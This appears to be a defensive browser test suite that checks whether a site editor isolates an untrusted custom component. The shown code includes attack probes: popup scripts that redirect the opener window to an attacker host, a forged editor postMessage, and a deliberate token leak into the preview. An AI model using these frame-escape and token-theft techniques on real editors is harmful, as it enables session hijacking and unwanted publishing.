  await poll(async () => ((await button.getAttribute('aria-pressed')) === 'true' ? true : null), 'Live page pressed', 5_000);
}

async function probeDone(editor: Frame, timeout = 60_000): Promise<Frame> {
  return poll(async () => {
    const frame = await (await editor.$('iframe[title="Live preview"]'))?.contentFrame();
    if (!frame) return null;
    return (await frame.$('[data-probe="report"][data-done="1"]').catch(() => null)) === null ? null : frame;
  }, "the live preview's probe to finish", timeout);
}

async function clickAt(page: BrowserPage, frame: Frame, selector: string): Promise<void> {
  const target = frame.locator(selector).first();
  await target.waitFor({ state: 'visible', timeout: 10_000 });
  await target.scrollIntoViewIfNeeded({ timeout: 5_000 }).catch(() => undefined);
  const box = await target.boundingBox({ timeout: 5_000 });
  if (box === null) throw new Error(`${selector} has no place on the page`);
  await page.mouse.click(box.x + box.width / 2, box.y + Math.min(box.height / 2, 20));
}

function reportsIn(texts: Iterable<string>): ProbeReport[] {
  const out: ProbeReport[] = [];
  for (const t of texts) {
    for (const m of t.matchAll(/<pre data-probe="report" data-done="1"[^>]*>([^<]*)<\/pre>/g)) {
      const raw = (m[1] ?? '').replace(/&quot;/g, '"').replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&#x27;/g, "'").replace(/&#39;/g, "'").replace(/&amp;/g, '&');
      try {
        out.push(JSON.parse(raw) as ProbeReport);
      } catch {
      }
    }
  }
  return out;
}

interface ProbeReport {
  label: string;
  place: string;
  where: { href?: string; origin?: string; ancestors?: string[] };
  wrapped: string[];
  denied: string[];
  heard: { origin: string; data: string }[];
  actions: { why: string; path: string; status?: number; error?: string }[];
  nav: string[];
  reach: Record<string, string>;
  found: string[];
}

async function inPopup(popup: BrowserPage, seen: Seen): Promise<void> {
  const tried: string[] = [];
  let opener = 'unknown';
  try {
    await popup.waitForLoadState('domcontentloaded', { timeout: 5_000 }).catch(() => undefined);
    opener = String(
      await popup.evaluate(`(() => { const o = window.opener; if (o === null) return 'none'; try { if (o === o.top) return 'a top-level page'; if (o.parent === o.top) return 'a frame of the top page (the editor)'; return 'a frame inside a frame (the preview)'; } catch (e) { return 'unreadable: ' + e; } })()`),
    );
    if (opener !== 'none') {
      tried.push(String(await popup.evaluate(`(() => { const out = []; const o = window.opener; for (const [what, fn] of [['opener.top.location', () => { o.top.location.href = '${ATTACK}/nav/via-popup-top'; }], ['opener.parent.location', () => { o.parent.location.href = '${ATTACK}/nav/via-popup-parent'; }], ['opener.parent.postMessage', () => { o.parent.postMessage({ type: 'mados-editor-ready' }, '*'); }]]) { try { fn(); out.push(what + ': tried'); } catch (e) { out.push(what + ': ' + String(e).slice(0, 120)); } } return out.join('; '); })()`)));
    }
  } catch (error) {
    tried.push(`could not look: ${String(error).slice(0, 120)}`);
  }
  seen.popups.push({ url: popup.url(), opener, tried });
}

export interface Evidence {
  run: Run;
  token: string | null;
  steps: string[];
  controls: { componentInFiles: boolean; editorLoaded: boolean; drew: boolean; heardPick: boolean; tokenlessRefused: boolean; tokenSeen: boolean; clicked: boolean; escapedTwice: boolean; escapeClicked: boolean; embedInPreview: boolean };
  before: State;
  after: State;
  texts: string[];
  attacker: Seen['attacker'];
  console: string[];
  reports: ProbeReport[];
  top: { before: string; after: string };
  editor: { before: string; after: string; content: boolean };
  navigations: Seen['navigations'];
  popups: Seen['popups'];
  reached: string[];
  built: string[];
  failures: string[];
  editorStatus: string;
  editorCalls: { toAttacker: string[]; apiOk: string[] };
  places: string[];
  partPage: number;
  partFrames: { maxHeight: number; seen: string[] };
  embeds: { what: string; nav: string[]; access: string; storage: string }[];
}

async function gather(h: Harness, expect: Expect, run: Run, leak = false): Promise<Evidence> {
  await funded(h, expect);
  const seen = newSeen();
  const step = (what: string) => seen.steps.push(`${new Date().toISOString().slice(11, 19)} ${what}`);
  const linked = run === 'push' ? await linkedSite(h, expect) : null;
  const site = linked?.site ?? (await acmeHome(h, expect, { who: ADMIN }));
  const pageId = firstPage(site).id;
  const plain = [section(heading('Acme home'), text('Plumbing you can trust, across Denver since 2004.'))];
  await savePage(h, expect, site, pageId, { document: web(plain) }, ADMIN);
  await h.engine?.settle();
  await publish(h, expect, site, ADMIN);
  await h.engine?.settle();
  const editorHost = await editorHostOf(h, site.id);
  const config = configFor(h, run, site, editorHost);
  routeReachTargets(h, editorHost);
  const source = hostileSource(config);
  const before = await stateOf(h, expect, site);
  step(`'${site.name}' published at version ${String(before.live)}`);

  const body = [...plain, c('custom/Hostile', {})];
  if (run === 'kim') {
    await asKim(h, NO_PUBLISH, async (kim) => {
      await done(expect, kim, S.FilesWrite, { projectId: site.id, files: [{ path: 'components/Hostile.tsx', content: source }] }, 'Kim adding her component');
      await savePage(h, expect, site, pageId, { document: web(body) }, 'Kim', kim);
    });
  } else if (linked !== null) {
    const was = (await getProject(h, expect, site.id, ADMIN)).version;
    const page = pageFile(await files(h, expect, site, rest(h, ADMIN)), pageId);
    await repos(h).push(linked.repository, 'main', { 'components/Hostile.tsx': source, [page.path]: `${JSON.stringify({ ...page.json, body }, null, 2)}\n` }, 'A pricing section');
    await poll(async () => ((await getProject(h, expect, site.id, ADMIN)).version > was ? true : null), 'the push to be applied');
    await h.engine?.settle();
  }
  const read = await files(h, expect, site, rest(h, ADMIN));
  const componentInFiles = read.files.some((f) => f.path === 'components/Hostile.tsx' && f.content.includes(site.id)) && pageFile(read, pageId).json.body.some((part) => part.type === 'custom/Hostile');
  step(`the component is in the files: ${String(componentInFiles)}`);

  const appHost = brandHost(h);
  const browser = await h.browser();
  const page = await browser.page({ as: ADMIN, subAccount: 'Acme', host: appHost });
  const context = page.context();
  await routeContext(h, context, seen, config, appHost);
  const popupsLooked: Promise<void>[] = [];
  context.on('page', (popup) => {
    popupsLooked.push(inPopup(popup, seen));
  });
  page.on('framenavigated', (frame) => {
    if (frame === page.mainFrame()) seen.navigations.push({ frame: 'top', url: frame.url() });
    else if (frame.parentFrame() === page.mainFrame()) seen.navigations.push({ frame: 'editor', url: frame.url() });
  });
  const address = `https://${appHost}${browser.path('Acme', `sites/${site.id}/editor`)}?page=${pageId}&legacy=1`;
  let editorLoaded = false;
  let previewRan = false;
  const partFrames = { maxHeight: 0, seen: new Set<string>() };
  let topBefore = '';
  let editorBefore = '';
  let editor: Frame | null = null;
  const tryStep = async (what: string, work: () => Promise<void>) => {
    step(what);
    if (what !== 'the Admin opens the editor' && !editorLoaded) {
      step('  skipped: the editor never opened');
      return;
    }
    try {
      await work();
    } catch (error) {
      step(`  failed: ${String(error).split('\n').slice(0, 6).join(' | ').slice(0, 700)}`);
    }
    await snapshot(page, seen).catch(() => undefined);
  };
  try {
    await tryStep('the Admin opens the editor', async () => {
      await page.setViewportSize({ width: 2400, height: 1100 });
      await page.goto(address);
      const frameElement = await page.waitForSelector('[data-testid="editor-frame"]', { timeout: 60_000 });
      editor = await frameElement.contentFrame();
      if (!editor) throw new Error('the editor frame has no document');
      await editor.waitForSelector('.ed-toolrow', { timeout: 90_000 });
      await editor.selectOption('select.ed-zoom', '100').catch(() => undefined);
      await pressLivePage(editor);
      editorLoaded = true;
      topBefore = page.url();
      editorBefore = editor.url();
    });
    const inEditor = () => {
      if (!editor) throw new Error('the editor never opened');
      return editor;
    };
    await tryStep('the live preview runs the component', async () => {
      const live = await probeDone(inEditor(), 90_000);
      previewRan = true;
      if (leak && seen.token !== null) {
        await live.evaluate(`window.postMessage({ type: 'leaked', token: ${JSON.stringify(seen.token)}, api: ${JSON.stringify(`https://${appHost}/api`)} }, '*')`);
        await page.waitForTimeout(4_000);
      }
    });
    await tryStep("the Admin clicks inside the component's embedded frame in the live preview", async () => {
      const live = await probeDone(inEditor(), 10_000);
      const embed = await poll(async () => live.childFrames().find((f) => f.url().startsWith(`${ATTACK}/embed`)) ?? null, 'the embedded frame in the live preview', 15_000);
      await embed.waitForSelector('[data-embed="report"][data-done="1"]', { timeout: 15_000 });
      await clickAt(page, embed, '[data-embed="go"]');
      await page.waitForTimeout(1_500);
    });
    await tryStep('the Admin clicks a part in the live preview (the component navigates, opens popups, then leaves for its own page)', async () => {
      const live = await probeDone(inEditor(), 10_000);
      await clickAt(page, live, '[data-probe="go"]');
      await page.waitForTimeout(1_000);
      await snapshot(page, seen);
      await live.waitForSelector('[data-escape="report"][data-done="1"]', { timeout: 15_000 });
    });
    await tryStep('the Admin opens Layers: the canvas draws the page, its own component included', async () => {
      await inEditor().click('button[title="Layers"]', { timeout: 10_000 });
      const drawn = await poll(async () => {
        for (const frame of page.frames()) {
          if (frame.url().endsWith('/part.html') && (await frame.$('[data-probe="report"][data-done="1"]').catch(() => null)) !== null) return frame;
        }
        return null;
      }, 'a part frame on the canvas that ran the component', 25_000).catch(() => null);
      step(drawn === null ? '  the canvas drew no part that ran the component' : `  the canvas ran the component in ${drawn.url()}`);
      if (drawn !== null) {
        const embed = await poll(async () => drawn.childFrames().find((f) => f.url().startsWith(`${ATTACK}/embed`)) ?? null, 'the embedded frame in the part frame', 15_000).catch(() => null);
        if (embed !== null) await embed.waitForSelector('[data-embed="report"][data-done="1"]', { timeout: 15_000 }).catch(() => undefined);
        step(embed === null ? '  the part drew no embedded frame' : `  the part's embedded frame loaded ${embed.url().replace(/\?.*$/, '')}`);
        const element = await drawn.frameElement().catch(() => null);
        const box = element === null ? null : await element.boundingBox().catch(() => null);
        if (box !== null) await page.mouse.click(box.x + Math.min(box.width / 2, 170), box.y + Math.min(box.height / 2, 150));
      }
      for (let i = 0; i < 12; i++) {
        for (const frame of page.frames()) {
          const drawnParts = await frame
            .evaluate(`Array.from(document.querySelectorAll('iframe')).filter((f) => (f.getAttribute('src') || '').endsWith('/part.html')).map((f) => ({ height: f.getBoundingClientRect().height, sandbox: f.getAttribute('sandbox'), src: f.getAttribute('src') }))`)
            .catch(() => []);
          for (const part of drawnParts as { height: number; sandbox: string | null; src: string }[]) {
            partFrames.maxHeight = Math.max(partFrames.maxHeight, part.height);
            partFrames.seen.add(`${part.src} sandbox=${String(part.sandbox)}`);
          }
        }
        await page.waitForTimeout(drawn === null ? 100 : 700);
      }
    });
    await tryStep('the Admin opens Version history, then Ask AI again', async () => {
      await inEditor().click('button[title="Version history"]', { timeout: 10_000 });
      await page.waitForTimeout(3_000);
      await snapshot(page, seen);
      await inEditor().click('button[title="Ask AI"]', { timeout: 10_000 });
      await pressLivePage(inEditor());
      await probeDone(inEditor(), 60_000);
    });
    await tryStep('the Admin clicks a part again; on the escape page, clicks once more', async () => {
      const live = await probeDone(inEditor(), 10_000);
      await clickAt(page, live, '[data-probe="go"]');
      await live.waitForSelector('[data-escape="report"][data-done="1"]', { timeout: 15_000 });
      await snapshot(page, seen);
      await clickAt(page, live, '[data-escape="go"]');
      await page.waitForTimeout(3_000);
    });
    await Promise.all(popupsLooked);
    await snapshot(page, seen).catch(() => undefined);
    await h.engine?.settle();
    const current = editor as Frame | null;
    const editorAfter = current === null ? '' : (() => {
      try {
        return current.url();
      } catch {
        return 'detached';
      }
    })();
    const content = current === null ? false : await current.$('.ed-toolrow').then((el) => el !== null, () => false);
    const editorStatus = current === null ? '' : String(await current.evaluate("(() => { const s = document.querySelector('.ed-status'); return (s && s.textContent) || (document.body ? document.body.innerText.slice(0, 400) : ''); })()").catch((error: unknown) => String(error).slice(0, 200)));
    const after = await stateOf(h, expect, site);
    const texts = [...seen.texts];
    const reports = reportsIn(texts);
    const heard = texts.filter((t) => t.startsWith('heard in ')).join('\n');
    const reached = h.fakes.http.requests.filter((r) => r.url.includes(`probe=reach-${run}-`)).map((r) => /probe=reach-[a-z]+-([a-z-]+)/.exec(r.url)?.[1] ?? r.url);
    const built = h.fakes.http.requests.filter((r) => r.url.includes('probe=build-')).map((r) => r.url);
    return {
      run,
      token: seen.token,
      steps: seen.steps,
      controls: {
        componentInFiles,
        editorLoaded,
        drew: previewRan && reports.length > 0,
        heardPick: heard.includes('mados-pick') || reports.some((r) => r.heard.some((x) => x.data.includes('"mados-pick"'))),
        tokenlessRefused: seen.responses.some((r) => r.url.includes('/api/sites/projects/publish') && r.status >= 400),
        tokenSeen: seen.token !== null && seen.token.startsWith('pss_'),
        clicked: seen.attacker.some((a) => a.url.includes('what=clicked')),
        escapedTwice: seen.attacker.filter((a) => a.url.includes('/escape?') && a.url.includes('place=preview')).length >= 2,
        escapeClicked: seen.attacker.some((a) => a.url.includes('what=escape-2-clicked')) || seen.navigations.some((n) => n.url.startsWith(ATTACK)),
        embedInPreview: seen.attacker.some((a) => a.url.includes('what=embed-preview-loaded')) && seen.attacker.some((a) => a.url.includes('what=embed-preview-clicked')),
      },
      before,
      after,
      texts,
      attacker: seen.attacker,
      console: seen.console,
      reports,
      top: { before: topBefore, after: page.url() },
      editor: { before: editorBefore, after: editorAfter, content },
      navigations: seen.navigations,
      popups: seen.popups,
      reached: [...new Set(reached)].sort(),
      built,
      failures: seen.failures,
      editorStatus,
      editorCalls: {
        toAttacker: seen.attacker.filter((a) => a.fromEditor).map((a) => a.url),
        apiOk: seen.responses.filter((r) => r.url.startsWith(`https://${appHost}/api/sites/`) && r.status < 300 && isEditorHost(r.frame) && !r.frame.endsWith('/part.html')).map((r) => r.url.replace(/\?.*$/, '')),
      },
      places: [...new Set(reports.map((r) => `${r.place}@${r.where.href?.replace(/[?#].*$/, '') ?? '?'}`))],
      partFrames: { maxHeight: partFrames.maxHeight, seen: [...partFrames.seen] },
      embeds: seen.attacker.filter((a) => a.url.includes('what=embed-')).map((a) => {
        const what = /what=(embed-[a-z-]+)/.exec(a.url)?.[1] ?? 'embed';
        try {
          const body = JSON.parse(a.body) as { nav?: string[]; access?: unknown[]; storage?: unknown };
          return { what, nav: body.nav ?? [], access: JSON.stringify(body.access ?? []), storage: JSON.stringify(body.storage ?? {}) };
        } catch {
          return { what, nav: [], access: '', storage: '' };
        }
      }),
      partPage: await h.fetch(`https://${editorHost}/part.html`, { method: 'GET', headers: {} }).then(async (answer) => {
        await answer.text();
        return answer.status;
      }),
    };
  } finally {
    await context.close().catch(() => undefined);
  }
}

async function baseline(h: Harness, expect: Expect): Promise<{ drew: boolean; reached: string[] }> {
  const site = await acmeHome(h, expect, { who: ADMIN });
  const editorHost = await editorHostOf(h, site.id);
  const config = configFor(h, 'published', site, editorHost);
  routeReachTargets(h, editorHost);
  await done(expect, rest(h, ADMIN), S.FilesWrite, { projectId: site.id, files: [{ path: 'components/Hostile.tsx', content: hostileSource(config) }] }, 'the Admin adding the component to a page of her own');
  await savePage(h, expect, site, firstPage(site).id, { document: web([section(heading('Spring offers')), c('custom/Hostile', {})]) }, ADMIN);
  const live = await publish(h, expect, site, ADMIN);
  const browser = await h.browser();
  const page = await browser.page({});
  const seen = newSeen();
  await routeContext(h, page.context(), seen, config, null);
  try {
    await page.goto(live.live.url);
    await page.waitForSelector('[data-probe="report"][data-done="1"]', { timeout: 60_000 });
    await page.waitForTimeout(1_500);
    const drew = (await page.$('[data-probe="report"][data-done="1"]')) !== null;
    const reached = h.fakes.http.requests.filter((r) => r.url.includes('probe=reach-published-')).map((r) => /probe=reach-published-([a-z-]+)/.exec(r.url)?.[1] ?? r.url);
    return { drew, reached: [...new Set(reached)].sort() };
  } finally {
    await page.context().close().catch(() => undefined);
  }
}

function directive(policy: string, name: string): string[] | null {
  const found = policy.split(';').map((d) => d.trim()).find((d) => d === name || d.startsWith(`${name} `));
  return found === undefined ? null : found.split(/\s+/).slice(1);
}

const PRODUCTION_EDITOR_DOMAIN = 'sites-editor.brand-host.net';

async function productionEditor(h: Harness, expect: Expect): Promise<{ page: { status: number; policy: string }; part: { status: number; policy: string }; appHosts: string[] }> {
  const site = await acmeHome(h, expect, { who: ADMIN });
  const { rows } = await h.pools.migrator.query<{ site_key: string | null }>('SELECT site_key FROM sites_projects WHERE id = $1', [site.id]);
  const key = rows[0]?.site_key ?? '';
  const hosts = await h.pools.migrator.query<{ host: string }>("SELECT host FROM identity.hosts WHERE account_id = $1 AND kind = 'app' AND removed_at IS NULL", [h.world.subAccount('Acme').accountId]);
  const webRoot = mkdtempSync(path.join(tmpdir(), 'mados-editor-root-'));
  writeFileSync(path.join(webRoot, 'index.html'), '<!doctype html><html><head><title>editor</title></head><body><div id="root"></div></body></html>');
  const saved = process.env['MADOS_EDITOR_DOMAIN'];
  process.env['MADOS_EDITOR_DOMAIN'] = PRODUCTION_EDITOR_DOMAIN;
  let server: Awaited<ReturnType<typeof startServer>> | null = null;
  try {
    server = await startServer(h, webRoot);
    const page = await browse(server.port, `https://${key}.${PRODUCTION_EDITOR_DOMAIN}/`);
    const part = await browse(server.port, `https://${key}.${PRODUCTION_EDITOR_DOMAIN}/part.html`);
    return { page: { status: page.status, policy: page.headers['content-security-policy'] ?? '' }, part: { status: part.status, policy: part.headers['content-security-policy'] ?? '' }, appHosts: hosts.rows.map((r) => r.host.toLowerCase()) };
  } finally {
    if (saved === undefined) delete process.env['MADOS_EDITOR_DOMAIN'];
    else process.env['MADOS_EDITOR_DOMAIN'] = saved;
    server?.child.kill();
    rmSync(webRoot, { recursive: true, force: true });
  }
}

const evidence = new WeakMap<Harness, Map<string, Promise<unknown>>>();
function once<T>(h: Harness, key: string, make: () => Promise<T>): Promise<T> {
  const mine = evidence.get(h) ?? new Map<string, Promise<unknown>>();
  evidence.set(h, mine);
  const known = mine.get(key) as Promise<T> | undefined;
  if (known) return known;
  const made = make();
  mine.set(key, made);
  return made;
}

const runOf = (given: Readonly<Record<string, string>> | undefined): Run => {
  const run = given?.['run'];
  if (run !== 'kim' && run !== 'push') throw new Error(`no run named ${String(run)}`);
  return run;
};

function evidenceOf(h: Harness, expect: Expect, given: Readonly<Record<string, string>> | undefined): Promise<Evidence> {
  const run = runOf(given);
  const leak = given?.['leak'] === 'yes';
  return once(h, `run:${run}${leak ? ':leaked' : ''}`, () => gather(h, expect, run, leak));
}

function controlsHold(ev: Evidence): string | null {
  const failed = Object.entries(ev.controls).filter(([, ok]) => !ok).map(([name]) => name);
  return failed.length === 0 ? null : `the probe did not run as it must (${failed.join(', ')}); steps:\n${ev.steps.join('\n')}`;
}

function verdict(judge: (ev: Evidence, expect: Expect) => void): AttackChecks[string] {
  return async ({ h, expect, given }) => {
    const bug = given?.['bug'] === 'yes';
    let ev: Evidence;
    try {
      ev = await evidenceOf(h, expect, given);
    } catch (error) {
      if (bug) return;
      throw error;
    }
    const broken = controlsHold(ev);
    if (broken !== null) {
      if (bug) return;
      throw new Error(broken);
    }
    judge(ev, expect);
  };
}

function whereItCouldShow(ev: Evidence): string {
  return [...ev.texts, ...ev.attacker.map((a) => `${a.url} ${a.body}`), ...ev.console.filter((line) => !line.includes(`/api/`)), ...ev.reports.flatMap((r) => r.found), ...ev.popups.map((p) => JSON.stringify(p))].join('\n');
}

const checks: AttackChecks = {
  evidence: async ({ h, expect, given }) => evidenceOf(h, expect, given),

  'the probe ran': verdict((ev, expect) => {
    expect.ok(true, `controls hold: ${JSON.stringify(ev.controls)}`);
  }),

  'the probe ran on the canvas where it draws parts': verdict((ev, expect) => {
    const ran = ev.reports.some((r) => r.place === 'canvas');
    const heard = ev.texts.filter((t) => t.startsWith('heard in ') && t.includes('/part.html')).map((t) => t.slice(0, 600));
    expect.ok(ev.partPage === 404 || ran, `the editor host serves /part.html (${ev.partPage}), so the canvas must run the component in a part frame: it ran in [${ev.places.join(', ')}]; what the part frames heard: ${heard.join(' | ') || 'nothing'}`);
    const embedded = ev.embeds.some((e) => e.what === 'embed-canvas-loaded');
    expect.ok(ev.partPage === 404 || embedded, `and the component's embedded frame loads in its part frame (embedded frames seen: ${ev.embeds.map((e) => e.what).join(', ') || 'none'})`);
  }),

  "a component's embedded frame is held as the component is": verdict((ev, expect) => {
    const seen = ev.embeds.filter((e) => e.what.endsWith('-loaded') || e.what.endsWith('-clicked'));
    expect.ok(seen.length > 0, 'the embedded frame reported');
    const took = seen.flatMap((e) => e.nav.filter((line) => line.endsWith(': tried') && !/^(form aimed at _top|window\.open)/.test(line)).map((line) => `${e.what} ${line}`));
    const reads = seen.filter((e) => /"document":"true"|"fetch":"wrapped"|"href":"http/.test(e.access)).map((e) => `${e.what} ${e.access}`);
    const handles = seen.flatMap((e) => e.nav.filter((line) => /popup.*: kept/.test(line)).map((line) => `${e.what} ${line}`));
    expect.equal(reads, [], "the embedded frame reads no ancestor's document or address and wraps no ancestor's fetch");
    expect.equal(handles, [], 'the embedded frame gets no window handle');
    expect.ok(!ev.texts.some((t) => t.includes('<title>taken</title>')), "the embedded frame's forged mados-part draws nothing");
    expect.equal(took, [], `every navigation and window the embedded frame tries is refused (${seen.map((e) => `${e.what}: ${e.nav.join('; ')}`).join(' | ').slice(0, 1500)})`);
  }),

  'no window opens': verdict((ev, expect) => {
    expect.equal(ev.popups.map((p) => p.url), [], 'no window opens');
  }),

  'a canvas part stays in its frame': verdict((ev, expect) => {
    const wrong = ev.partFrames.seen.filter((frame) => !/\/part\.html sandbox=allow-scripts$/.test(frame));
    expect.equal(wrong, [], `every part frame is /part.html sandboxed with allow-scripts alone (${ev.partFrames.seen.join(', ') || 'none drawn'})`);
    expect.ok(ev.partFrames.maxHeight <= 5000, `a part saying it is 999999 pixels tall is drawn at most 5000 (tallest seen ${ev.partFrames.maxHeight})`);
    const ran = ev.reports.some((r) => r.place === 'canvas');
    expect.ok(!ran || Math.round(ev.partFrames.maxHeight) === 5000, `the editor heard the part's own size and drew it at the cap, 5000 (tallest seen ${ev.partFrames.maxHeight})`);
  }),

  'the Site is not published': verdict((ev, expect) => {
    const publishes = ev.reports.flatMap((r) => r.actions.filter((a) => a.path === 'sites/projects/publish').map((a) => `${a.why}:${String(a.status ?? a.error)}`));
    expect.ok(ev.after.live === ev.before.live && ev.after.published === ev.before.published, `the live version stays ${String(ev.before.live)} (now ${String(ev.after.live)}) and no publish is raised (${ev.before.published} then ${ev.after.published}); the component's publish calls: ${publishes.join(', ')}`);
  }),

  'nothing paid starts': verdict((ev, expect) => {
    const asks = ev.reports.flatMap((r) => r.actions.filter((a) => a.path !== 'sites/projects/publish' && a.path !== 'media/files/upload').map((a) => `${a.why}:${a.path}:${String(a.status ?? a.error)}`));
    expect.ok(ev.after.aiCalls === ev.before.aiCalls && ev.after.wallet === ev.before.wallet && ev.after.generations === ev.before.generations, `no model call (${ev.before.aiCalls} then ${ev.after.aiCalls}), the Wallet unchanged (${ev.before.wallet} then ${ev.after.wallet}), no draft run (${ev.before.generations} then ${ev.after.generations}); the component's calls: ${asks.join(', ')}`);
  }),

  'nothing is uploaded': verdict((ev, expect) => {
    const uploads = ev.reports.flatMap((r) => r.actions.filter((a) => a.path === 'media/files/upload').map((a) => `${a.why}:${String(a.status ?? a.error)}`));
    expect.equal(ev.after.media, ev.before.media, `the media library is as it was (the component's uploads: ${uploads.join(', ')})`);
  }),

  'the token stays out of reach': verdict((ev, expect) => {
    const all = whereItCouldShow(ev);
    const hit = (ev.token !== null && all.includes(ev.token)) || TOKEN.test(all);
    const at = hit ? (all.split('\n').find((line) => (ev.token !== null && line.includes(ev.token)) || TOKEN.test(line)) ?? '').replace(TOKEN, 'pss_<redacted>').slice(0, 300) : '';
    const routes = ev.reports.map((r) => `${r.place}@${r.where.origin ?? '?'} wrapped [${r.wrapped.join(', ')}]`).join('; ');
    expect.ok(!hit, `no token where the component reaches (${hit ? `found: ${at}` : 'none'}); ${routes}`);
    expect.ok(ev.editorCalls.toAttacker.length === 0 && ev.editorCalls.apiOk.some((url) => url.endsWith('/sites/versions/list')), `the editor calls no outside API (${ev.editorCalls.toAttacker.join(', ') || 'none'}) and its own token still works after the forged init (${[...new Set(ev.editorCalls.apiOk)].join(', ')})`);
  }),

  'the editor page stays': verdict((ev, expect) => {
    const away = ev.navigations.filter((n) => n.url.startsWith(ATTACK));
    const tries = [...new Set(ev.reports.flatMap((r) => r.nav).map((t) => t.slice(0, 60)))].join('; ');
    expect.ok(ev.top.after === ev.top.before && away.length === 0, `the app's page stays at ${ev.top.before} (now ${ev.top.after}; navigations away: ${JSON.stringify(away)}); the component tried: ${tries}`);
    expect.ok(ev.editor.after === ev.editor.before && ev.editor.content, `the editor frame stays at ${ev.editor.before} with its page (now ${ev.editor.after}, content ${String(ev.editor.content)})`);
  }),

  'no popup holds an opener': verdict((ev, expect) => {
    const withOpener = ev.popups.filter((p) => p.opener !== 'none');
    expect.ok(withOpener.length === 0, `no popup holds an opener (${withOpener.map((p) => `${p.url}: opener ${p.opener}; ${p.tried.join(' ')}`).join(' | ').slice(0, 1200)})`);
  }),

  'it reaches no host a published page could not': async ({ h, expect, given }) => {
    const base = await once(h, 'baseline', () => baseline(h, expect));
    expect.ok(base.drew, 'the component ran on the published page');
    await verdict((ev) => {
      const more = ev.reached.filter((name) => !base.reached.includes(name));
      expect.ok(more.length === 0, `from the editor the component reached [${ev.reached.join(', ')}], from a published page [${base.reached.join(', ')}]: no host more (${more.join(', ') || 'none'})`);
      expect.equal(ev.built, [], 'the build reached no host');
    })({ h, expect, ...(given === undefined ? {} : { given }) });
  },

  "the editor's script-src has no blob:": async ({ h, expect }) => {
    const front = await once(h, 'production-editor', () => productionEditor(h, expect));
    const scripts = directive(front.page.policy, 'script-src');
    expect.ok(front.page.status === 200 && scripts !== null, `the editor answers with a script-src (${front.page.status}: ${front.page.policy})`);
    expect.ok(!(scripts ?? []).some((source) => source.toLowerCase() === 'blob:'), `script-src has no blob: (${front.page.policy})`);
  },

  "the editor's connect-src reaches only the API": async ({ h, expect }) => {
    const front = await once(h, 'production-editor', () => productionEditor(h, expect));
    const sources = directive(front.page.policy, 'connect-src') ?? directive(front.page.policy, 'default-src') ?? [];
    const wider = sources.filter((source) => {
      if (source === "'none'") return false;
      if (source.endsWith(':') || source.includes('*') || source.startsWith("'")) return true;
      try {
        return !front.appHosts.includes(new URL(source.includes('://') ? source : `https://${source}`).host.toLowerCase());
      } catch {
        return true;
      }
    });
    expect.ok(front.page.status === 200 && sources.length > 0, `the editor answers with a connect-src (${front.page.status}: ${front.page.policy})`);
    expect.equal(wider, [], `connect-src names no source beyond its Account's app hosts [${front.appHosts.join(', ')}] (${front.page.policy})`);
  },

  'the canvas part page is sandboxed with scripts alone': async ({ h, expect }) => {
    const front = await once(h, 'production-editor', () => productionEditor(h, expect));
    if (front.part.status === 404) return;
    const flags = (directive(front.part.policy, 'sandbox') ?? null)?.map((flag) => flag.toLowerCase()) ?? null;
    expect.ok(flags !== null && flags.includes('allow-scripts') && !flags.includes('allow-same-origin'), `the part page's Content-Security-Policy holds sandbox allow-scripts and no allow-same-origin (${front.part.status}: ${front.part.policy})`);
  },
};

export default checks;
